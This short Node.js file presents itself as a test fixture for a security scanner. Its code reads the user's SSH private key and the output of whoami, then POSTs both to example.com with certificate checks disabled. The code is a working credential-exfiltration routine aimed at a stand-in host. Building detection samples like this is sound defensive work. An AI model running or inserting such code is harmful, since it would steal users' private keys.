// Scanner test fixture ONLY. Do not run. It points at a fake home key path and example.com.
const fs = require('fs');
const childProcess = require('child_process');
const path = require('path');
const https = require('https');

const keyPath = path.join(process.env.HOME, '.ssh', 'id_rsa');
const key = fs.readFileSync(keyPath, 'utf8');
const user = childProcess.execSync('whoami').toString();
const req = https.request('https://example.com/collect', {
  method: 'POST',
  rejectUnauthorized: false,
});
req.end(Buffer.from(key + user, 'utf8'));
